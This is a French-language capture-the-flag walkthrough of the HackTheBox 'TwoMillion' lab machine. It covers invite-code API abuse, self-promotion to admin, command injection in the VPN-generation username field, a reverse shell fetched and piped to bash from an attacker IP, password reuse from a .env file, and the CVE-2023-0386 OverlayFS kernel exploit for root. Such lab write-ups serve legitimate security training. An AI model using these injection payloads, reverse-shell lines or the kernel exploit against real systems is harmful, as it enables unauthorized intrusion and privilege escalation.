---
description: >-
  TwoMillion HackTheBox Easy Linux machine writeup covering abusing the API to generate a valid invite code, abusing the API to elevate our privilege to administrator, Command injection via poorly designed API functionality, and information leakage, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# TwoMillion HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/TwoMillion" %}

{% hint style="warning" %}
**Skills:**

* Abusing the API to generate a valid invite code
* Abusing the API to elevate our privilege to administrator
* Command injection via poorly designed API functionality
* Information Leakage
* Privilege Escalation via Kernel Exploitation (CVE-2023-0386) - OverlayFS Vulnerability
{% endhint %}

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (3013).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (3014).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.221 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (3015).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 2million.htb-oN targeted
```

<figure><img src="../../../.gitbook/assets/image (3017).png" alt=""><figcaption></figcaption></figure>

## Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (3018).png" alt=""><figcaption></figcaption></figure>

#### Découverte de ressources avec Gobuster

```bash
gobuster dir -u http://2million.htb/ \
-w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
-t 100 -r --exclude-length 1674
```

<figure><img src="../../../.gitbook/assets/image (3020).png" alt=""><figcaption></figcaption></figure>

#### Découverte du fichier `inviteapi.min.js`

Ce fichier JavaScript est fortement obfusqué à l’aide de la technique classique `eval(function(p,a,c,k,e,d){...})`. Après déobfuscation, deux fonctions intéressantes apparaissent :

* `verifyInviteCode(code)` : envoie un code d'invitation à `/api/v1/invite/verify`
* `makeInviteCode()` : fait une requête à `/api/v1/invite/how/to/generate`

<figure><img src="../../../.gitbook/assets/image (3021).png" alt=""><figcaption></figcaption></figure>

## Exploitation de l’API – Génération d’un code d’invitation

#### Appel initial :

```bash
curl -X POST \
     -H "Content-Type: application/json" \
     http://2million.htb/api/v1/invite/how/to/generate
```

Réponse

> {"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."}#

#### Déchiffrement ROT13 → nouvelle URL :

{% embed url="https://rot13.com/" %}

<figure><img src="../../../.gitbook/assets/image (3022).png" alt=""><figcaption></figcaption></figure>

In order to generate the invite code, make a POST request to /api/v1/invite/generate

#### Requête :

```bash
curl -X POST \
     -H "Content-Type: application/json" \
     http://amillion.htb/api/v1/invite/generate
```

<figure><img src="../../../.gitbook/assets/image (3023).png" alt=""><figcaption></figcaption></figure>

Réponse (base64) :

* V1VPSUYtTEs2OFgtSFVHVFctRE9YMVM=

Décodage :

```bash
echo "V1VPSUYtTEs2OFgtSFVHVFctRE9YMVM=" | base64 -d; echo
```

WUOIF-LK68X-HUGTW-DOX1S

Nous utilisons ce code pour créer un compte sur le site.

<figure><img src="../../../.gitbook/assets/image (3024).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (3025).png" alt="" width="389"><figcaption></figcaption></figure>

## Exploitation de l'API HACKTHEBOX

<figure><img src="../../../.gitbook/assets/image (3026).png" alt=""><figcaption></figcaption></figure>

#### Observation de l’API

En visitant `/api`, on observe les routes disponibles

<figure><img src="../../../.gitbook/assets/image (3027).png" alt=""><figcaption></figcaption></figure>

#### Tentative de génération de config VPN (échec initial)

```bash
curl -v -X POST \
     -H "Content-Type: application/json" \
     --cookie "session=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate
```

Réponse : non autorisé.

<figure><img src="../../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

#### Modification de notre rôle via l’API

<figure><img src="../../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

Nous testons la modification des paramètres utilisateur avec la route :

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update
```

> {"status":"danger","message":"Missing parameter: email"}

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com"}'
```

> {"status":"danger","message":"Missing parameter: is\_admin"}

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com", "is_admin": 1}'
```

> Réponse :
>
> {"id":15,"username":"Jordan","is\_admin":1}

<figure><img src="../../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

#### Vérification de notre statut admin

```bash
curl -s -X GET \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/auth | jq
{
  "message": true
}
```

<figure><img src="../../../.gitbook/assets/image (461).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE via Injection de Commande

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan@jordan.com"}'
```

<figure><img src="../../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

Tentative d’injection de commande dans le champ `username` :

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;id #"}'
```

<figure><img src="../../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

1. **Serveur de fichiers**

```bash
echo 'bash -i >& /dev/tcp/10.10.14.88/443 0>&1' > index.html
python3 -m http.server 80
```

2. **Netcat en écoute**

```bash
nc -nvlp 443
```

3. **Envoi de la commande**

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;curl http://10.10.14.88 | bash"}'    
```

Nous obtenons un shell inversé

<figure><img src="../../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>

## Escalade de privilèges

#### Découverte de fichiers sensibles

En fouillant les fichiers accessibles depuis notre shell, nous découvrons un fichier `.env` caché contenant des identifiants pour la base de données :

```bash
DATABASE=htb_prod
USERNAME=admin
PASSWORD=SuperDuperPass123
```

<figure><img src="../../../.gitbook/assets/image (465).png" alt=""><figcaption></figcaption></figure>

Nous repérons également la présence d’un second utilisateur nommé `admin`.

<figure><img src="../../../.gitbook/assets/image (466).png" alt=""><figcaption></figcaption></figure>

#### Réutilisation de mot de passe

En testant les identifiants découverts, nous constatons que l’utilisateur système `admin` utilise le **même mot de passe** que celui de la base de données.

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (467).png" alt=""><figcaption></figcaption></figure>

Cette mauvaise pratique nous permet d’obtenir une **connexion SSH** :

#### Courriel système

<figure><img src="../../../.gitbook/assets/image (470).png" alt=""><figcaption></figcaption></figure>

À la connexion, un message nous informe de la présence d’un **nouveau mail**. En le lisant, on obtient une information cruciale :

> Hey admin,
>
> I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

<figure><img src="../../../.gitbook/assets/image (471).png" alt=""><figcaption></figcaption></figure>

Ce message nous met sur la piste d’une **vulnérabilité connue dans OverlayFS** :\
**CVE-2023-0386** – une faille d’escalade de privilèges locale dans le noyau Linux.

## Exploitation de CVE-2023-0386 – OverlayFS Privilege Escalation

> OverlayFS permet de superposer des systèmes de fichiers. Dans certaines versions du noyau Linux, une mauvaise gestion des capacités permet à un utilisateur non privilégié d’exécuter du code avec les **droits root**.

{% embed url="https://github.com/puckiestyle/CVE-2023-0386" %}

**Étapes d’exploitation**

1. **Cloner l’exploit** depuis notre machine locale :

```bash
git clone https://github.com/puckiestyle/CVE-2023-0386
cd CVE-2023-0386
make all
```

2. **Transférer les fichiers** compilés vers la machine cible (`scp`, `python -m http.server`, etc.).

<figure><img src="../../../.gitbook/assets/image (472).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (473).png" alt=""><figcaption></figcaption></figure>

2. **Sur la machine cible**, exécuter dans **deux terminaux** :

* Terminal A :

```bash
./fuse ./ovlcap/lower ./gc
```

* Terminal B :

```bash
./exp
```

Si tout se passe bien, nous obtenons un shell **root**

<figure><img src="../../../.gitbook/assets/image (474).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (475).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (468).png" alt="" width="409"><figcaption></figcaption></figure>
